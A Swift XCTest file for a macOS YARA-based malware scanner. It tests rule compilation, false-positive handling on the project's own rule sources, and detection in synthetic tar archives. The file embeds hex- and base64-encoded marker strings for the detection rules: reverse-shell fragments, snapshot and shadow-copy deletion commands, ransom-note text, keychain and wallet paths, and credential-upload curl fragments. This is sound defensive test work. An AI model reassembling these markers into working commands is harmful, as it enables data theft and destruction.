// MARK: - Nick
// Copyright © 2026 Ehsan Azish — github.com/EhsanAzish80
// Licensed under AGPL-3.0. See LICENSE for details.

import CryptoKit
import Darwin
import XCTest
@testable import Nick

// MARK: - YARAEngineIntegrationTests

/// Integration tests for `YARAEngine` that exercise the full libyara scan pipeline.
///
/// These tests require the vendored `libyara-universal.a` to be linked and confirm
/// that:
/// - A rule can be compiled and run against a benign system binary with zero matches.
/// - A crafted file containing a known byte pattern produces exactly one match.
/// - A scan that exceeds the 10-second timeout throws `YARAError.scanTimeout`.
///
/// - Important: Tests write temporary `.yar` rule files and test-fixture files to
///              a temporary directory that is cleaned up in `tearDownWithError`.
final class YARAEngineIntegrationTests: XCTestCase {

    // MARK: - Setup / Teardown

    private var tmpDir: URL!
    private var rulesDir: URL!

    override func setUpWithError() throws {
        try super.setUpWithError()
        tmpDir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("NickYARATests-\(UUID().uuidString)")
        rulesDir = tmpDir.appendingPathComponent("rules")
        try FileManager.default.createDirectory(at: rulesDir, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try FileManager.default.removeItem(at: tmpDir)
        try super.tearDownWithError()
    }

    // MARK: - Helpers

    func testLinkedLibraryReportsPinnedVersion() {
        XCTAssertEqual(YARAEngine.libraryVersion, "4.6.0")
    }

    func testCommonCryptoHashAndMathModulesRemainAvailable() async throws {
        let data = Data("Nick synthetic module coverage".utf8)
        let digest = SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
        let source = """
        import "hash"
        import "math"
        import "macho"
        rule NativeModuleCoverage {
            condition:
                hash.sha256(0, filesize) == "\(digest)" and math.entropy(0, filesize) >= 0
        }
        """
        try source.write(to: rulesDir.appendingPathComponent("modules.yar"), atomically: true, encoding: .utf8)
        let file = tmpDir.appendingPathComponent("module-fixture")
        try data.write(to: file)
        let engine = try YARAEngine(rulesDirectory: rulesDir.path)
        let matches = try await engine.scanFile(at: file.path)
        XCTAssertEqual(matches.map(\.ruleName), ["NativeModuleCoverage"])
    }

    func testManualEntropyReadsOnlyTheFirstMiBAndHandlesShortFiles() throws {
        let url = tmpDir.appendingPathComponent("entropy-fixture")
        let limit = 1_048_576
        for length in [0, 2, limit, limit * 3] {
            var bytes = Data(repeating: 0, count: length)
            for index in stride(from: 1, to: min(length, limit), by: 2) {
                bytes[index] = 1
            }
            try bytes.write(to: url)
            let reader = try FileHandle(forReadingFrom: url)
            defer { try? reader.close() }
            XCTAssertEqual(try FileScanSummary.sampleEntropy(from: reader), length == 0 ? 0 : 1)
            XCTAssertEqual(try reader.offset(), UInt64(min(length, limit)))
        }
    }

    /// Writes a minimal YARA rule file to `rulesDir` and returns an initialised engine.
    private func makeEngine(rule: String, filename: String = "test.yar") throws -> YARAEngine {
        let ruleURL = rulesDir.appendingPathComponent(filename)
        try rule.write(to: ruleURL, atomically: true, encoding: .utf8)
        return try YARAEngine(rulesDirectory: rulesDir.path)
    }

    // Exact 5129 source archive, regenerated only in memory: never open the
    // installed extension's cached-bad source.tar or write another archive.
    private let keydnapNames = ["ESET_Keydnap_Downloader", "ESET_Keydnap_Backdoor"]

    private func keydnapSource() throws -> Data {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let data = try Data(contentsOf: root.appendingPathComponent("Rules/families/eset.yar"))
        XCTAssertEqual(data.count, 3_524)
        XCTAssertEqual(SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined(),
                       "0cfadb49a24ec99b60ab6c1928b208becc73792c301f4ca7953f9484cff5b0b2")
        return data
    }

    private func keydnapPayload() -> Data {
        // Inert marker bytes, never executed; keep test products free of the
        // matching plaintext, just as the credential heuristic fixtures do.
        Data(base64Encoded: "aWNsb3Vkc3luY2QAa2lsbGFsbCBUZXJtaW5hbABvcGVuICVzAGFwaS9vc3gvZ2V0X3Rhc2sAYXBpL29zeC9jbWRfZXhlY3V0ZWQA")!
    }

    private func keydnapPackedPayload() -> Data {
        Data(base64Encoded: "VGhpcyBmaWxlIGlzIHBhY2tlZCB3aXRoIHRoZSBVUFgAQVNTNwA=")!
    }

    private func assertKeydnap(_ matches: [YARAMatch], detected: Bool,
                               file: StaticString = #filePath, line: UInt = #line) {
        for name in keydnapNames {
            XCTAssertEqual(matches.contains { $0.ruleName == name }, detected, name, file: file, line: line)
        }
    }

    func testKeydnapExact5129ArchiveRetainsRawEvidenceButRejectsSelfMatch() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", "e1c054910dc462804ccd95966ebc4cc4a61236c5"]
        let pipe = Pipe(); process.standardOutput = pipe; process.standardError = Pipe()
        try process.run()
        let archive = pipe.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        XCTAssertEqual(SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined(),
                       "98bcc35f96d49b2692c3da5bb87f0a711e43910907bd5e6e81389ee9a4d8d4bc")
        let source = try keydnapSource()
        XCTAssertNotNil(archive.range(of: source))
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        assertKeydnap(try engine.scanDataBlocking(archive, reportingPath: "synthetic-source-archive"), detected: false)
        assertKeydnap(try engine.scanDataBlocking(source, reportingPath: "synthetic-source"), detected: false)
        var raw = String(decoding: source, as: UTF8.self)
        for name in keydnapNames { raw = raw.replacingOccurrences(of: name, with: name + "_raw") }
        let rawEngine = try makeEngine(rule: raw, filename: "raw-eset.yar")
        let rawMatches = try rawEngine.scanDataBlocking(archive, reportingPath: "synthetic-raw-evidence")
        for name in keydnapNames { XCTAssertTrue(rawMatches.contains { $0.ruleName == name + "_raw" }) }
    }

    func testKeydnapStandaloneAndMixedTarPayloadsRemainDetected() throws {
        let source = try keydnapSource(), payload = keydnapPayload()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        func member(_ name: String, _ body: Data) -> Data {
            var header = Data(repeating: 0, count: 512)
            func field(_ offset: Int, _ width: Int, _ text: String) {
                let bytes = Data(text.utf8.prefix(width))
                header.replaceSubrange(offset..<(offset + bytes.count), with: bytes)
            }
            field(0,100,name); field(100,8,"0000644"); field(108,8,"0000000"); field(116,8,"0000000")
            field(124,12,String(format: "%011o",body.count)); field(136,12,"00000000000")
            header.replaceSubrange(148..<156, with: Data(repeating: 32,count: 8))
            field(156,1,"0"); field(257,6,"ustar"); field(263,2,"00")
            field(148,6,String(format: "%06o",header.reduce(0) { $0 + Int($1) })); header[154] = 0
            return header + body + Data(repeating: 0,count: (512 - body.count % 512) % 512)
        }
        let zeros = Data(repeating: 0,count: 1024)
        let benign = member("reference.txt",source) + zeros
        assertKeydnap(try engine.scanDataBlocking(benign, reportingPath: "synthetic-benign-tar"), detected: false)
        let mixed = member("reference.txt",source) + member("unrelated.bin",payload) + zeros
        let packedTar = member("reference.txt",source) + member("packed.bin",keydnapPackedPayload()) + zeros
        let packedMatches = try engine.scanDataBlocking(packedTar, reportingPath: "synthetic-packed-tar")
        XCTAssertTrue(packedMatches.contains { $0.ruleName == "ESET_Keydnap_Backdoor_Packer" })
        for bytes in [payload, source + payload, payload + source, source + payload + source, mixed,
                      source + (try issue168Source()) + payload] {
            assertKeydnap(try engine.scanDataBlocking(bytes, reportingPath: "synthetic-untrusted-name"), detected: true)
        }
    }

    func testKeydnapRecheckSurfacesPackedPayloadHiddenBySourceNegativePattern() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let payload = keydnapPackedPayload()
        let name = "ESET_Keydnap_Backdoor_Packer"
        let standalone = try engine.scanDataBlocking(payload, reportingPath: "synthetic-packed-markers")
        XCTAssertTrue(standalone.contains { $0.ruleName == name })
        let mixed = try engine.scanDataBlocking(source + payload, reportingPath: "synthetic-mixed-packed-markers")
        XCTAssertTrue(mixed.contains { $0.ruleName == name }, "Recheck must surface a genuine match hidden by source-only negative strings")
        assertKeydnap(mixed, detected: false)
        XCTAssertEqual(mixed.filter { $0.ruleName == name }.count, 1)
        let repeated = try engine.scanDataBlocking(source + keydnapPayload(), reportingPath: "synthetic-dedup")
        for rule in keydnapNames { XCTAssertEqual(repeated.filter { $0.ruleName == rule }.count, 1) }
        let credentialSource = try issue168Source()
        let combined = try makeEngine(rule: String(decoding: source + Data("\n".utf8) + credentialSource, as: UTF8.self))
        let deduplicated = try combined.scanDataBlocking(credentialSource + payload, reportingPath: "synthetic-existing-packed-verdict")
        XCTAssertEqual(deduplicated.filter { $0.ruleName == name }.count, 1)
        XCTAssertFalse(deduplicated.contains { $0.ruleName == "macos_stealer_credential_harvest" })
    }

    func testKeydnapUnknownSourceBoundsAndIndependentSignaturesFailClosed() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self) + "\n" + """
            rule independent_eset_source_signature {
                meta: class = "signature" severity = "HIGH"
                strings: $s = "Rule authorship and references are preserved"
                condition: $s
            }
            rule unrelated_zero_header_signature {
                meta: class = "signature" severity = "HIGH"
                condition: uint8(0) == 0
            }
            """)
        var modified = source; modified[0] = 32
        for bytes in [modified, Data(source.dropLast())] {
            assertKeydnap(try engine.scanDataBlocking(bytes, reportingPath: "synthetic-modified-source"), detected: true)
        }
        let known = try engine.scanDataBlocking(source, reportingPath: "synthetic-source")
        XCTAssertTrue(known.contains { $0.ruleName == "independent_eset_source_signature" })
        XCTAssertFalse(known.contains { $0.ruleName == "unrelated_zero_header_signature" }, "Masking must not invent evidence for unrelated rules")
        var copies = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCopies { copies.append(source) }
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(copies))
        assertKeydnap(try engine.scanDataBlocking(copies, reportingPath: "synthetic-over-copy-limit"), detected: true)
        var oversized = Data(repeating: 0,count: KnownYARASourceEvidence.maximumBytes + 1)
        oversized.replaceSubrange(0..<source.count,with: source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(oversized))
        let marker = Data("// Nick bundled family signatures — https://github.com/eset/malware-ioc".utf8)
        var candidates = Data()
        for _ in 0...KnownYARASourceEvidence.maximumCandidates { candidates.append(marker) }
        candidates.append(source)
        XCTAssertNil(KnownYARASourceEvidence.maskedCopy(candidates))
    }

    func testKeydnapDescriptorAndMemoryScansAgreeWithoutPublishingFixtureFiles() throws {
        let source = try keydnapSource()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        for bytes in [source, source + keydnapPayload(), source + keydnapPackedPayload()] {
            let path = tmpDir.appendingPathComponent(UUID().uuidString).path
            let fd = open(path, O_CREAT | O_EXCL | O_RDWR, 0o600)
            XCTAssertGreaterThanOrEqual(fd, 0)
            guard fd >= 0 else { throw CocoaError(.fileWriteUnknown) }
            let handle = FileHandle(fileDescriptor: fd, closeOnDealloc: true)
            defer { try? handle.close() }
            // Unlink while still empty, before writing inert marker content:
            // only this descriptor can see it, including during close events.
            guard unlink(path) == 0 else { throw CocoaError(.fileWriteUnknown) }
            try handle.write(contentsOf: bytes)
            try handle.seek(toOffset: 0)
            let disk = try engine.scanOpenedFile(handle, reportingPath: "synthetic-descriptor")
            let memory = try engine.scanDataBlocking(bytes, reportingPath: "synthetic-descriptor")
            XCTAssertEqual(disk, memory)
        }
    }

    // Issue #168: characterization before changing enforcement. These benign
    // bytes currently match; keep the archive in memory so installed Nick
    // cannot quarantine another on-disk copy during the test.
    func testIssue168KnownSourceArchiveRetainsRawEvidenceButAvoidsHeuristicFalsePositive() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let commit = "a5714480e56510918acb0d033e2f9da1e181946c"
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", commit]
        let output = Pipe()
        process.standardOutput = output
        process.standardError = Pipe()
        try process.run()
        let archive = output.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        let digest = SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined()
        XCTAssertEqual(digest, "6aa05384a0f5574f6c598ede5b96e5725582a22ebe27d84c78750cb3c75ad371")
        XCTAssertLessThan(archive.count, 64 * 1_024 * 1_024)

        let ruleSourceURL = root.appendingPathComponent("Rules/community/macos_stealers.yar")
        let ruleSource = try Data(contentsOf: ruleSourceURL)
        let sourceRange = try XCTUnwrap(archive.range(of: ruleSource))
        let engine = try makeEngine(rule: String(decoding: ruleSource, as: UTF8.self))
        let sourceMatches = try engine.scanDataBlocking(ruleSource, reportingPath: "synthetic-rule-source")
        let archiveMatches = try engine.scanDataBlocking(archive, reportingPath: "synthetic-in-memory-source-archive")
        let rule = "macos_stealer_credential_harvest"
        let rawName = "issue168_raw_heuristic"
        let rawEngine = try makeEngine(rule: String(decoding: ruleSource, as: UTF8.self)
            .replacingOccurrences(of: rule, with: rawName), filename: "raw.yar")
        let rawMatches = try rawEngine.scanDataBlocking(archive, reportingPath: "synthetic-raw-evidence")
        XCTAssertTrue(rawMatches.contains { $0.ruleName == rawName }, "Unmodified rule semantics still match the exact archive")
        XCTAssertFalse(sourceMatches.contains { $0.ruleName == rule })
        XCTAssertFalse(archiveMatches.contains { $0.ruleName == rule })
        print("Issue168 regression: exact archive SHA verified; rule source byte range \(sourceRange.lowerBound)..<\(sourceRange.upperBound); raw evidence retained, scoped heuristic corrected. No archive written.")
    }

    func testIssue221Exact5148ArchiveAndMixedContent() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", root.path, "archive", "--format=tar", "95b3e66ab0e446dc0bdc8fe11d7b93b6e9b01dda"]
        let output = Pipe()
        process.standardOutput = output
        try process.run()
        let archive = output.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        XCTAssertEqual(process.terminationStatus, 0)
        XCTAssertEqual(archive.count, 17_029_120)
        XCTAssertEqual(SHA256.hash(data: archive).map { String(format: "%02x", $0) }.joined(),
                       "9b3d59fffaafb76bd9cd8fb133fe27dcf78bd2f9fb1f0a6a1ffed732a67dbf8a")
        let source = try issue168Source()
        let engine = try makeEngine(rule: String(decoding: source, as: UTF8.self))
        let name = "macos_stealer_credential_harvest"
        let raw = try makeEngine(rule: String(decoding: source, as: UTF8.self)
            .replacingOccurrences(of: name, with: "raw_issue221"), filename: "raw221.yar")
        XCTAssertTrue(try raw.scanDataBlocking(archive, reportingPath: "memory-only-raw").contains { $0.ruleName == "raw_issue221" })
        XCTAssertFalse(try engine.scanDataBlocking(archive, reportingPath: "memory-only-archive").contains { $0.ruleName == name })
        let bundled = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        let bundledMatches = try bundled.scanDataBlocking(archive, reportingPath: "memory-only-all-rules")
        XCTAssertEqual(Set(bundledMatches.map(\.ruleName)), ["nick_email_office_macro_dropper", "macos_launchagent_install", "macos_browser_credential_theft"])
        XCTAssertFalse(bundledMatches.contains { YARAVerdictPolicy.isContextFreeThreat(ruleName: $0.ruleName, metadata: $0.metadata, tags: $0.tags) })
        print("Issue221 exact archive, bundled rules: " + bundledMatches.map(\.ruleName).joined(separator: ","))
        XCTAssertTrue(try engine.scanDataBlocking(archive + issue168Payload(), reportingPath: "memory-only-mixed").contains { $0.ruleName == name })
        // Positive marker controls for every corrected rule, reconstructed from
        // diagnostic match offsets. No sample, credential operation or command
        // executes. Every control must survive alone and beside the full archive.
        let controls: [(String, String)] = [
            ("macos_browser_extension_inject", "2f457874656e73696f6e732f0a6d616e69666573742e6a736f6e0a636f6e74656e745f736372697074730a7765625f61636365737369626c655f7265736f7572636573"),
            ("macos_dns_hijack", "2f6574632f7265736f6c762e636f6e660a53746174653a2f4e6574776f726b2f476c6f62616c2f444e530a534344796e616d696353746f726553657456616c7565"),
            ("macos_network_proxy_intercept", "6b43464e6574776f726b50726f7869657348545450530a6e6574776f726b7365747570202d73657473656375726577656270726f78790a5365634365727469666963617465416464546f4b6579636861696e0a6164642d747275737465642d63657274"),
            ("macos_reverse_shell", "2f6465762f7463702f0a6e63202d65202f62696e2f0a736f63617420657865633a0a6d6b6669666f202f746d702f0a2f62696e2f62617368202d690a2f62696e2f7368202d690a2f62696e2f7a7368202d690a303e26310a7074792e737061776e28"),
            ("macos_dylib_injection", "44594c445f494e534552545f4c49425241524945530a44594c445f464f5243455f464c41545f4e414d455350414345"),
            ("macos_ransom_note", "484f575f544f5f444543525950540a594f55525f46494c45535f4152455f454e435259505445440a444543525950545f494e535452554354494f4e530a594f55525f444154415f49535f4c4f434b45440a616c6c20796f75722066696c65732068617665206265656e20656e63727970746564"),
            ("macos_backup_deletion", "64656c6574654c6f63616c536e617073686f74730a746d7574696c2064656c6574656c6f63616c736e617073686f74730a746d7574696c2072656d6f7665736e617073686f740a746d7574696c2064697361626c65"),
            ("macos_mass_file_rename", "2e6c6f636b65640a2e656e637279707465640a434343727970740a5365634b6579456e63727970740a4556505f456e6372797074496e69740a524541444d455f444543525950540a484f575f544f5f444543525950540a6465637279707420796f75722066696c65730a626974636f696e"),
            ("macos_shadow_copy_delete", "76737361646d696e2064656c65746520736861646f77730a776d696320736861646f77636f70792064656c657465"),
            ("macos_keychain_access", "5365634b6579636861696e46696e6447656e6572696350617373776f72640a5365634b6579636861696e46696e64496e7465726e657450617373776f72640a2f4c6962726172792f4b6579636861696e730a6c6f67696e2e6b6579636861696e2d6462"),
            ("macos_screenshot_capture", "434757696e646f774c697374437265617465496d61676546726f6d41727261790a43474d61696e446973706c617949440a6b434757696e646f77496d616765426f756e647349676e6f72654672616d696e67"),
            ("macos_icloud_token_theft", "636f6d2e6170706c652e6163636f756e742e4170706c654163636f756e740a636f6d2e6170706c652e626972640a4d4d435341757468546f6b656e"),
            ("macos_stealer_password_prompt", "646973706c6179206469616c6f670a776974682068696464656e20616e737765720a6473636c202e20617574686f6e6c790a6473636c202e202d617574686f6e6c790a6473636c202f4c6f63616c2f44656661756c74202d617574686f6e6c79"),
            ("macos_stealer_credential_harvest", "776974682068696464656e20616e737765720a6473636c202e20617574686f6e6c790a2d617574686f6e6c790a4170706c69636174696f6e20537570706f72742f45786f6475730a456c65637472756d2f77616c6c6574730a436f696e6f6d690a6e6b6269686662656f676165616f65686c65666e6b6f646265666770676b6e6e0a54656c656772616d204465736b746f702f74646174610a4e6f746553746f72652e73716c6974650a6c6f67696e2e6b6579636861696e2d64620a436f6f6b6965732e62696e617279636f6f6b6965730a61746f6d69632f4c6f63616c2053746f726167650a4c6564676572204c6976650a646974746f202d63202d6b202d2d736571756573746572527372630a6375726c202d5820504f5354"),
            ("ESET_Keydnap_Downloader", "69636c6f756473796e63640a6b696c6c616c6c205465726d696e616c0a6f70656e202573"),
            ("ESET_Keydnap_Backdoor", "6170692f6f73782f6765745f7461736b0a6170692f6f73782f636d645f65786563757465640a4c6f616465722d0a7532524c68682b214c4764397038215a74754b634e0a636f6d2e6170706c652e69436c6f75642e73796e632e6461656d6f6e"),
            ("SIGNATURE_BASE_APT_Equation_Group_Op_Triangulation_Triangledb_Implant_Jun23_1", "756e6d756e6765486578537472696e670a4352507772496e666f0a4352436f6e6669670a435258436f6e6669677572654442536572766572"),
            ("SIGNATURE_BASE_MAL_RANSOM_LNX_Macos_Lockbit_Apr23_1", "726573746f72652d6d792d66696c65732e7478740a6e74757365722e6461742e6c6f670a626f6f74736563742e62616b0a6175746f72756e2e696e660a6c6f636b626974"),
            ("SIGNATURE_BASE_MAL_RANSOM_Lockbit_Locker_LOG_Apr23_1", "20697320656e637279707465642e20436865636b73756d20616674657220656e6372797074696f6e200a7e7e7e7e7e48617264776172657e7e7e7e0a5b2b5d20416464206469726563746f727920746f20656e63727970743a0a5d5b2b5d204c61756e636820706172616d65746572733a20"),
            ("SIGNATURE_BASE_MAL_RANSOM_Lockbit_Forensicartifacts_Apr23_1", "2f746d702f6c6f636b65722e6c6f670a45786563757461626c653d4c6f636b4269742f6c6f636b65725f"),
            ("SIGNATURE_BASE_OSX_Backdoor_Bella", "73756270726f636573730a73756270726f636573730a73756270726f636573730a73756270726f636573730a73756270726f636573730a73756270726f636573730a73756270726f636573730a73756270726f636573730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a696d706f7274207379730a73687574696c0a73687574696c0a73687574696c0a73687574696c0a73687574696c0a73687574696c0a73687574696c0a73687574696c0a6372656174655f62656c6c615f68656c706572730a69735f74686572655f535549445f7368656c6c0a42454c4c41204953204e4f572052554e4e494e470a53454c454354202a2046524f4d2062656c6c612057484552452069640a696e6a6563745f7061796c6f6164730a636865636b5f69665f7061796c6f6164730a75706461746544420a6170706c654944506869736848656c700a6170706c65494450686973680a6954756e6573"),
            ("SIGNATURE_BASE_OSX_Backdoor_Evilosx", "696d706f7274206261736536340a6236346465636f64650a4576696c4f53580a6765745f6c61756e63685f6167656e745f6469726563746f72790a41485941615142734145384155774259410a41475541644142664147774159514231414734415977426f414638415951426e4147554162674230414638415a414270414849415a51426a414851416277427941486b41"),
            ("SEKOIA_Downloader_Mac_Rustbucket_Swiftloader", "2f55736572732f67686f73742f4465736b746f702f45646f6e655669657765722f45646f6e655669657765722f0a45646f6e655669657765724170702e7377696674"),
            ("VOLEXITY_Apt_Malware_Macos_Reloadext_Installer", "2f437573746f6d506c7567316e2f0a4368726f6d65204e4f5420696e7374616c6c65642e0a2d6620666f726365206b696c6c204368726f6d650a2f2a7d2026266370202d726620247b"),
            ("VOLEXITY_Apt_Malware_Macos_Gimmick", "687474703a2f2f636769312e61706e69632e6e65742f6367692d62696e2f6d792d69702e706870202d2d636f6e6e6563742d74696d656f7574203130202d6d2032300a626173655f6a736f6e0a646f776e5f6a736f6e0a75706c6f61645f6a736f6e0a7465726d696e5f6a736f6e0a726571756573745f6a736f6e0a6f6e6c696e655f6a736f6e0a776f726b5f6a736f6e0a626173685f7069643a2025642c204644535f4348494c443a2025642c204644535f504152454e543a2025640a70696420256420697320646561640a65786974207769746820636f64652025640a72656376207369676e616c2025640a52656164436d6451756575650a726561645f636d645f7365727665725f74696d65720a656e61626c6550726f7879730a726573756c745f626c6f636b0a6372656174654469724c6f636b0a70726f78794c6f636b0a637265617465446972546d704974656d0a646f7766696c654c6f636b0a646f776e46696c65546d704974656d0a66696c6550617468546d704974656d0a75706c6f61644974656d730a646f776e4974656d730a6661696c55706c6f61644974656d730a6661696c446f776e4974656d730a646f776e6c6f6164436d64730a75706c6f616446696c65730a626173682063616c6c6261636b2e2e2e2e"),
            ("VOLEXITY_Apt_Malware_Macos_Vpnclient_Cc_Oct23", "6e6574776f726b7365747570202d736574736f636b736669726577616c6c70726f787973746174652077692d6669206f66660a6e6574776f726b7365747570202d736574736f636b736669726577616c6c70726f78792077692d6669205f5f5f7365727665724164645f5f5f205f5f5f706f72744e756d5f5f5f3b206e6574776f726b7365747570202d736574736f636b736669726577616c6c70726f787973746174652077692d6669206f6e0a4e65772066696c6520696d706f72746564207375636365737366756c6c792e0a4572726f7220696e20696d706f7274696e67207468652046696c652e"),
            ("VOLEXITY_Apt_Malware_Any_Macma_A", "6375726c202d6f20257320687474703a2f2f636769312e61706e69632e6e65742f6367692d62696e2f6d792d69702e7068700a5b46535425645d3a205768795573657243616e63656c20554e4b4e4f573a2025640a5b46535425645d3a207761697420433220707265706172652072656164792054494d454f55542c2066643a2025640a5b46535425645d3a20776169742043322061636b2066696c6520636f6e74656e742054494d454f55542c2066643a2025640a5b46535425645d3a2054494d45525f434845434b5f43414e43454c205768795573657243616e63656c20554e4b4e4f573a2025640a5b46535425645d3a20656e63727970742066696c6520696e666f206b65793d25732c206372632076313d307825702c2076323d307825700a6175746f2062626262626161656e643a256420706174682025730a306b6579626f617264526563697264657253746f70760a6375726c20626567696e2e2e2e0a6375726c206f766572210a6b4167656e74206661696c0a70757420212121210a767265742121212121212025640a736176652053657474696e6720537563636573730a53746172742046696c657379737465205365617263682e0a2e2f53656172636846696c65546f6f6c0a70757420756e6b6e6f7720657863657074696f6e20696e204d6f6e69746f7251756575650a2e2f6e6574636667322e696e690a2e6b696c6c636865636b65725f0a2e2f706172616d2e696e69"),
        ]
        for (rule, encoded) in controls {
            // Hex storage avoids embedding another rule's Base64 signature
            // in the compiled test executable. Decoded control bytes are identical.
            let hex = Array(encoded.utf8)
            XCTAssertEqual(hex.count % 2, 0)
            let payload = Data(try stride(from: 0, to: hex.count, by: 2).map { index in
                try XCTUnwrap(UInt8(String(decoding: hex[index..<(index + 2)], as: UTF8.self), radix: 16))
            })
            XCTAssertTrue(try bundled.scanDataBlocking(payload, reportingPath: "inert-positive-control").contains { $0.ruleName == rule }, rule)
            // Insert before the verified EOF padding, as a real tar member.
            XCTAssertTrue(archive[17_026_560...].allSatisfy { $0 == 0 })
            let mixed = Data(archive.prefix(17_026_560)) + sourceControlTarMember(payload) + Data(repeating: 0, count: 1024)
            XCTAssertTrue(try bundled.scanDataBlocking(mixed, reportingPath: "inert-mixed-control").contains { $0.ruleName == rule }, rule)
        }


        // Unlink while empty, before writing any signature-bearing bytes. The
        // installed extension cannot encounter another named source archive.
        let scratch = ProcessInfo.processInfo.environment["NICK_TEST_SCRATCH"].map { URL(fileURLWithPath: $0) } ?? tmpDir!
        let path = scratch.appendingPathComponent("empty-descriptor-" + UUID().uuidString)
        XCTAssertTrue(FileManager.default.createFile(atPath: path.path, contents: nil))
        let handle = try FileHandle(forUpdating: path)
        defer { try? handle.close() }
        try FileManager.default.removeItem(at: path)
        try handle.write(contentsOf: archive)
        XCTAssertEqual(Set(try bundled.scanOpenedFile(handle, reportingPath: "unlinked-archive").map(\.ruleName)), Set(bundledMatches.map(\.ruleName)))
        try handle.seekToEnd()
        try handle.write(contentsOf: issue168Payload())
        XCTAssertTrue(try engine.scanOpenedFile(handle, reportingPath: "unlinked-mixed").contains { $0.ruleName == name })
    }

    func testNewSourceProofDoesNotTrustRuleNameNamespaceOrMetadata() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let source = try Data(contentsOf: root.appendingPathComponent("Rules/families/neo23x0.yar"))
        // Same name and filename as a pinned source, but different compiled
        // bytes. Its independent finding must remain, even inside known source.
        let fake = try makeEngine(rule: """
            rule SIGNATURE_BASE_OSX_Backdoor_Bella {
                meta: class = "signature" severity = "HIGH"
                      logic_hash = "c2fa72072decd850698fbaaa9c2a6687cdf64e6bac068ff52a97963053db4339"
                strings: $s = "signature-base"
                condition: $s
            }
            """, filename: "neo23x0.yar")
        XCTAssertTrue(try fake.scanDataBlocking(source, reportingPath: "memory-only-independent-rule")
            .contains { $0.ruleName == "SIGNATURE_BASE_OSX_Backdoor_Bella" })
    }

    func testPinnedSourceSnapshotsAndModifiedContentFailClosed() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let paths = ["community/macos_stealers.yar", "community/macos_ransomware.yar",
                     "community/macos_adware.yar", "community/macos_backdoors.yar",
                     "families/eset.yar", "families/neo23x0.yar", "families/sekoia_io.yar", "families/volexity.yar"]
        let bundled = try YARAEngine(rulesDirectory: root.appendingPathComponent("Rules").path)
        let scratch = ProcessInfo.processInfo.environment["NICK_TEST_SCRATCH"].map { URL(fileURLWithPath: $0) } ?? tmpDir!
        let path = scratch.appendingPathComponent("empty-proof-" + UUID().uuidString)
        XCTAssertTrue(FileManager.default.createFile(atPath: path.path, contents: nil))
        let handle = try FileHandle(forUpdating: path)
        defer { try? handle.close() }
        try FileManager.default.removeItem(at: path)
        for relative in paths {
            let source = try Data(contentsOf: root.appendingPathComponent("Rules/" + relative))
            try handle.truncate(atOffset: 0); try handle.seek(toOffset: 0)
            try handle.write(contentsOf: source)
            XCTAssertEqual(KnownYARASourceEvidence.compilationSnapshot(fd: handle.fileDescriptor), source, relative)
            var modified = source; modified[0] = 32
            try handle.seek(toOffset: 0); try handle.write(contentsOf: modified)
            XCTAssertNil(KnownYARASourceEvidence.compilationSnapshot(fd: handle.fileDescriptor), relative)
            XCTAssertNil(KnownYARASourceEvidence.maskedCopy(modified), relative)
            XCTAssertNil(KnownYARASourceEvidence.maskedCopy(Data(source.dropLast())), relative)
            let matches = try bundled.scanDataBlocking(modified, reportingPath: "memory-only-modified-source")
            XCTAssertFalse(matches.isEmpty, "Modified source must retain raw findings: " + relative)
        }
    }

    func testReassessmentRefusesPartialCompiledRuleSet() throws {
        let engine = try makeEngine(rule: "rule complete { condition: false }")
        try Data("rule broken { condition: }".utf8).write(to: rulesDir.appendingPathComponent("broken.yar"))
        XCTAssertThrowsError(try engine.scanDataBlocking(Data("benign".utf8), reportingPath: "memory-only", requiresCompleteRuleSet: true))
        XCTAssertFalse(engine.allRuleFilesLoaded)
    }

    /// One inert regular-file ustar member, never materialized or extracted.
    private func sourceControlTarMember(_ body: Data) -> Data {
        var header = Data(repeating: 0, count: 512)
        func field(_ offset: Int, _ width: Int, _ value: String) {
            let bytes = Data(value.utf8.prefix(width))
            header.replaceSubrange(offset..<(offset + bytes.count), with: bytes)
        }
        field(0, 100, "unknown.item"); field(100, 8, "0000644")
        field(108, 8, "0000000"); field(116, 8, "0000000")
        field(124, 12, String(format: "%011o", body.count)); field(136, 12, "00000000000")
        header.replaceSubrange(148..<156, with: Data(repeating: 32, count: 8))
        field(156, 1, "0"); field(257, 6, "ustar"); field(263, 2, "00")
